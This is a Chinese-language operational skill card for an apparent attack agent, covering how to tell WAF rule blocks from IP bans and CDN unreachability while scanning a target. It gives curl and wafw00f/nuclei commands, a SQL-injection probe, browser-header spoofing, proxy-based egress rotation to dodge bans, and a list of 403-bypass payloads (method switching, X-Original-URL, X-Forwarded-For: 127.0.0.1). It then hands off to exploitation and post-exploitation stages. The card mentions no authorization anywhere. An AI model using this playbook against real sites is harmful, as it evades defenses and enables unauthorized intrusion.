---
name: waf-id-baseline
aliases: ["所有请求都是同一张拦截页", "换个UA结果就变了", "扫一半整站502", "怀疑被封但不确定"]
description: >-
  见到 403、拦截页、「IP 已被封禁」、扫到一半整站 502 时的分层判定工序。触发：所有请求都是同一张
  拦截页、换个 UA 结果就变、疑似被封但不确定、不知道要不要换出口。产出：三层分离结论
  （IP 封禁 / 规则拦截 / 调度不可达）+ WAF 指纹 + 出口轮换判据与可换可不换的硬条件。
group: recon
chain_stage: ① 信息收集
absorbed:
  - waf-detector（厂商指纹与检测维度）
  - ip-ban-vs-waf-rule（头部规则 vs 出口封禁的分离实验）
  - egress-rotation（出口轮换与代理池选择）
  - waf-block-layer-triage（nginx / 框架 / 边缘三层的 404 与拦截码归属）
version: 1.0.0
---

# WAF 识别与封禁分层判定

## 一、触发信号

- 状态码侧：`403` / `405` / `406` / `501` / `502` / `000`（超时）突然出现，而之前同一路径是 `200`。
- 文案侧：「当前 IP 因异常访问已被永久封禁」「请稍后再试」「访问被拒绝」「安全运行环境检测」「请完成验证」，或一张纯 HTML 的拦截页。
- 行为侧：`curl` 一发就挂，浏览器打开正常；换一个 UA / 补全 Header 结果就变；同站静态首页 200，业务前缀 403。
- 时机侧：刚跑完一轮扫描/爆破，紧接着整集群 `502`、`RemoteDisconnected`。
- 需求侧：用户说「是不是被封了」「要不要换 IP」「怎么绕过这个 WAF」。

## 二、判据（先分层，再谈厂商）

| 档位 | 门槛 | 记什么 |
|---|---|---|
| `rule-block-confirmed` | ① 同出口换到已知 200 路由仍 200 ② 被拦路径补全完整 Chrome 头后返回**业务错误**（「账号不能为空」「参数错误」）或状态码变化 ③ 注入关键字那条请求仍被拦 | 层位（nginx/框架/边缘）+ 拦截页指纹 + 触发关键字 |
| `ipban-confirmed` | ① 外部多节点对同一 URL 回 `200` ② 本机同路径全 `403`/`000` ③ 换到**从未用过**的干净出口立刻恢复 | 被禁出口 IP + 首次被封请求 + 恢复时间 |
| `waf-unverified` | 头/Cookie/拦截页指向某厂商，但**没做**「规则 vs IP」的分离实验 | 只进台账，不进结论 |
| `false-positive` | 把默认 `curl` UA 触发的反爬当 IP 封禁；把中国 CDN 对海外出口的 `000`（调度不可达）当封禁；把框架自己的 404 当 WAF；把应用抛的通用 500 当成功 | 记排除原因 |

**硬门槛：没做「外部节点对照 + 同出口换路径 + 补全头」这三步之前，不许写下「被封」或「有 WAF」。** 这两种结论处置相反，猜错一个就白烧一轮出口或白丢整个成果。

## 三、命令

### 3.1 先建基线，再判层（永远不要拿裸 curl 首发受保护前缀）

```bash
UA='Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/131.0.0.0 Safari/537.36'
# 基线：一个确定存在的路由
curl -sk -o /dev/null -w 'base  %{http_code} %{size_download} %{time_total}\n' "https://<TARGET>/"
curl -sk -o /dev/null -w 'api   %{http_code} %{size_download} %{time_total}\n' "https://<TARGET>/<KNOWN-API>"
# 受保护前缀：第一发就带全套头
curl -sk -o /dev/null -w 'prot  %{http_code} %{size_download}\n' \
 -H "User-Agent: $UA" -H 'Accept: application/json, text/plain, */*' -H 'Accept-Language: zh-CN,zh;q=0.9' \
 -H "Origin: https://<TARGET>" -H "Referer: https://<TARGET>/" -H 'X-Requested-With: XMLHttpRequest' \
 -H 'Sec-Fetch-Site: same-site' -H 'Sec-Fetch-Mode: cors' -H 'Sec-Fetch-Dest: empty' \
 -H 'Content-Type: application/json' "https://<TARGET>/<PROTECTED-PREFIX>"
```

```bash
# 同出口换路径：区分「路径规则」与「整出口被封」
for p in / /favicon.ico /robots.txt /<KNOWN-API> /login /admin/ /api/v1/user/list; do
  printf '%-24s ' "$p"
  curl -sk -o /dev/null -w '%{http_code} %{size_download}\n' -H "User-Agent: $UA" "https://<TARGET>$p"
done
```

```bash
# 三层归属：146B 左右的 <center>nginx</center> 是 nginx 自己发的；框架 404 页说明请求到了应用
curl -sk "https://<TARGET>/<BLOCKED-PATH>" -o /tmp/blk.html -D /tmp/blk.h -w '%{http_code} %{size_download}\n'
wc -c /tmp/blk.html; head -c 400 /tmp/blk.html; grep -iE '^(server|set-cookie)' /tmp/blk.h
```

### 3.2 三态分离实验（IP 封 / 规则拦 / 调度不可达）

```bash
# (a) 外部节点对照——一次调用定「目标死没死」
curl -s "https://check-host.net/check-http?host=https%3A%2F%2F<TARGET>%2F&max_nodes=6" \
  -H 'Accept: application/json' | tee /tmp/ch.json
RID=$(jq -r '.request_id' /tmp/ch.json); sleep 12
curl -s "https://check-host.net/check-result/$RID" -H 'Accept: application/json' | jq -c .
# 判读：多数节点 ["OK","200","<ip>"] → 目标活着、只有我被封
#       节点同样 5xx → 真源站故障，停打
#       分片（部分 OK 部分 000）→ 先按「我被封」处理
```

```bash
# (b) 干净出口对照：只差头部、逐字节相同的一对请求（永久封禁时必须在两个不同出口上做）
ssh <VPS> "curl -sk -o /dev/null -w 'bare %{http_code} %{size_download}\n' https://<TARGET>/<PROTECTED-PREFIX>"
ssh <VPS> "curl -sk -o /dev/null -w 'full %{http_code} %{size_download}\n' \
  -H 'User-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/131.0.0.0 Safari/537.36' \
  -H 'Origin: https://<TARGET>' -H 'Referer: https://<TARGET>/' \
  https://<TARGET>/<PROTECTED-PREFIX>"
```

```bash
# (c) 编码变形只对「匹配原始串」的规则有效：裸路径被封、同路径编码后出现应用层业务错误（含 traceId）→ 命中原始串规则
curl -sk "https://<TARGET>/platform/auth/%6Cogin" -o /tmp/enc.html -w '%{http_code}\n'
grep -oiE 'traceId|"code":|"msg":' /tmp/enc.html | head -3
```

### 3.3 厂商指纹（判层之后再认厂商）

```bash
wafw00f -a "https://<TARGET>" | tee /tmp/wafw.txt
nuclei -u "https://<TARGET>" -t http/technologies/waf-detect.yaml -silent
curl -skI "https://<TARGET>/" | grep -iE 'server|x-powered-by|set-cookie|cf-ray|x-sucuri|x-waf|x-cdn|x-nws|x-swift|aliyungf|acw_tc|x-via|bigip|x-akamai|x-cache|x-amz-cf-id'
curl -sk "https://<TARGET>/<BAD-PATH>?id=1%27%20or%201%3D1--" -o /tmp/inj.html -w '%{http_code} %{size_download}\n'
head -c 600 /tmp/inj.html
```

| 指纹 | 指向 |
|---|---|
| `cf-ray` + `server: cloudflare` | Cloudflare（规则在边缘，源站直连可绕） |
| `set-cookie: acw_tc` / `aliyungf_tc` / `x-swift-*` | 阿里云 WAF / CDN |
| `set-cookie: yunsuo_session` / 拦截页 `sorry, your request has been blocked` | 安全狗 / 云锁一类主机层 |
| `set-cookie: safeline-*` / `sl-session` | 雷池 SafeLine |
| `server: nginx` + 146B `<center>nginx</center>` | **不是 WAF**，是 nginx `location deny` / `if` 规则 |
| `BIGipServer<pool>` Cookie | F5 BIG-IP ASM |
| `x-amz-cf-id` / `via: ...cloudfront` | CloudFront（WAF 规则挂在 CloudFront） |
| 406 / 405 且 body 极短无常规头 | 自研反爬或 TLS 层规则（`wafw00f` 常漏报） |

```bash
# 协议/版本侧信道：有的 WAF 只拦 HTTP/1.1 或只拦特定 TLS 版本
curl -sk --http1.1 -o /dev/null -w 'h1.1 %{http_code}\n' "https://<TARGET>/<PROTECTED-PREFIX>"
curl -sk --http2   -o /dev/null -w 'h2   %{http_code}\n' "https://<TARGET>/<PROTECTED-PREFIX>"
curl -sk --tlsv1.2 --tls-max 1.2 -o /dev/null -w 'tls12 %{http_code}\n' "https://<TARGET>/"
```

### 3.4 出口轮换判据（换 or 不换，只看这几行）

| 观测 | 结论 | 动作 |
|---|---|---|
| 外部多节点 200，本机全封禁码 / `000` | 出口被封 | **换**，换从未用过的干净出口 |
| 补全头后封禁码 → 业务错误 | 头部/反爬规则 | **不换**，补头继续打 |
| 所有出口一致 403，拦截页含注入关键字 | 规则命中 | **不换**，改通道（query → body / header / cookie）或改编码 |
| 解析到大陆 CDN 段且海外出口全 `000` | 调度不可达 | 换到能到大陆的出口；再换海外 IP 一律无效 |
| `429` + `time_total` 阶梯上升 | 速率限流 | 换 + 降速；先测阈值 k |
| 换 3 个不同 ASN 结果完全一致 | 全局配置 / 真风控 | 停手，换目标或改业务路径 |

```bash
# 出口轮换（只用命令级代理参数，绝不改本机网络设置）
curl -sk -x "socks5h://127.0.0.1:<PORT>" -o /dev/null -w '%{http_code}\n' "https://<TARGET>/"
curl -sk -x "http://<PROXY_HOST>:<PROXY_PORT>" -H "User-Agent: $UA" -o /dev/null -w '%{http_code} %{size_download}\n' "https://<TARGET>/<PROTECTED-PREFIX>"
# 换完出口先做「干净性自证」：中立站点确认该出口本身可用，再打目标
curl -s -x "socks5h://127.0.0.1:<PORT>" -o /dev/null -w 'egress %{http_code}\n' https://api.ipify.org
```

### 补充：401-403-bypass-techniques 的可执行细节

> 源卡 `hermes-skills/security/401-403-bypass-techniques/SKILL.md`（12502 B）已并入本卡；以下是从该卡命令面提炼的可执行细节。

**2. HTTP METHOD BYPASS**

```bash
GET  /admin → 403
POST /admin → 200  ✓
PUT  /admin → 200  ✓
PATCH /admin → 200  ✓
DELETE /admin → 200  ✓
OPTIONS /admin → 200  ✓ (may leak allowed methods)
TRACE /admin → 200  ✓ (may reflect headers — XST)
HEAD /admin → 200  ✓ (same as GET but no body — confirms access)
```

**9. QUICK REFERENCE — KEY PAYLOADS**

```http
# Top 10 quick-wins (try these first)
GET /admin/     HTTP/1.1        # trailing slash
GET /Admin      HTTP/1.1        # case change
GET /admin%20   HTTP/1.1        # trailing space
GET /./admin    HTTP/1.1        # dot segment
GET //admin     HTTP/1.1        # double slash
POST /admin     HTTP/1.1        # method change
GET / HTTP/1.1                  # X-Original-URL bypass
X-Original-URL: /admin
GET /admin HTTP/1.1             # IP whitelist bypass
X-Forwarded-For: 127.0.0.1
GET /admin;.css HTTP/1.1        # IIS path param
```

**3. HEADER-BASED BYPASS**

```http
GET / HTTP/1.1
X-Original-URL: /admin

GET / HTTP/1.1
X-Rewrite-URL: /admin
```

## 四、升级路径

| 拿到什么 | 下一步 | 交给谁 |
|---|---|---|
| 判为规则拦截且层位已定 | 换通道/编码后重打原洞 | `unauth-exploit` / `api-docs-delta` |
| 判为 IP 封禁 | 换出口后重扫 | `recon-pipeline` / `nuclei-scan` |
| 认到具体厂商 | 查该厂商绕过矩阵 | `waf-bypass-methodology` |
| 源站直连可用 | 绕边缘，规则全部失效 | `cdn-origin-trace` |
| 429/验证码是真风控（3 个 ASN 一致） | 记为风控观察，重排噪声预算 | `campaign-plan` |
| 拦截是主机层（安全狗/云锁） | 主机层绕过与后渗透 | `post-exp-ops` |

## 五、常见假阴性

1. **默认 `curl/x.y` UA 本身就是触发器** → 受保护前缀一发即永久封禁、随后整站 403。所以第一次请求就必须带全套头，「先用裸 curl 探一下」的代价是整条出口。
2. **中国 CDN 对海外解析器只回大陆 IP** → 海外出口全 `000`，既不是被封也不是站挂；换多少海外代理都没用。
3. **静态首页 200 就判「API 也干净」** → 反爬规则按路径分组，业务前缀必须用带全套头的那条请求本身读业务错误码。
4. **`wafw00f` 无指纹就当没有 WAF** → 自研/白牌/只做 TLS 层的厂商查不出；406/405 短路响应也算证据。
5. **146B `<center>nginx</center>` 当 WAF** → 那是 nginx 的 `location deny`，处置是改路径/改前缀白名单，不是绕过 WAF。
6. **编码变形对匹配 `$uri` 的规则无效** → `%61dmin` 解码后仍是 `admin`。只有匹配 `$request_uri` 的规则才吃单字符编码。
7. **一个出口跑挂就断言「所有出口都被封」** → 封禁逐出口累积，先证明手里的出口是干净的。
8. **同一个出口做「无头 vs 有头」对照** → 永久封禁时第二发只会拿到 403，对照组做不出来；必须用两条全新出口。

## 六、清理与留痕

- 出口台账逐条记：`出口 IP / ASN / 时间 / 首个被封请求 / 是否自解 / 恢复时间`，换出口前先查台账避免重复踩同一个坑。
- 代理只用命令级参数（`curl -x`），**不写系统代理、不改 `/etc/hosts`、不重启网络**；临时代理用完即卸。
- 判定实验的原始响应（状态码、`size_download`、body 前 400 字节、响应头）落 `runs/waf-<target>-<ts>.txt`，报告里「不是被封」这个结论全靠它。
- 不在目标侧批量制造探测路径日志：优先复用已存在的路由做对照，受保护路径发数控制在个位数。
- 结论写清档位：`rule-block-confirmed` 可以写「边缘规则拦截」，`waf-unverified` 只能写「疑似 WAF，未分离验证」。

## 七、与相邻卡的分工

- `cdn-origin-trace`：本卡判出「规则在边缘拦」之后，去那张卡找源站直连——本卡不做溯源。
- `campaign-plan`：噪声预算与停止条件在开工前定，本卡的 429/封禁读数回流给它调整速率。
- `waf-bypass-methodology`：本卡只负责识别与分层，具体载荷变形与规则绕过交给它。
- `osint-people-mail`：喷洒前的锁定阈值测量在那张卡做；本卡只处理「被 403 挡住」这类传输层问题。
- `recon-pipeline`：换出口之后的重扫由流水线承接，本卡不跑扫描。
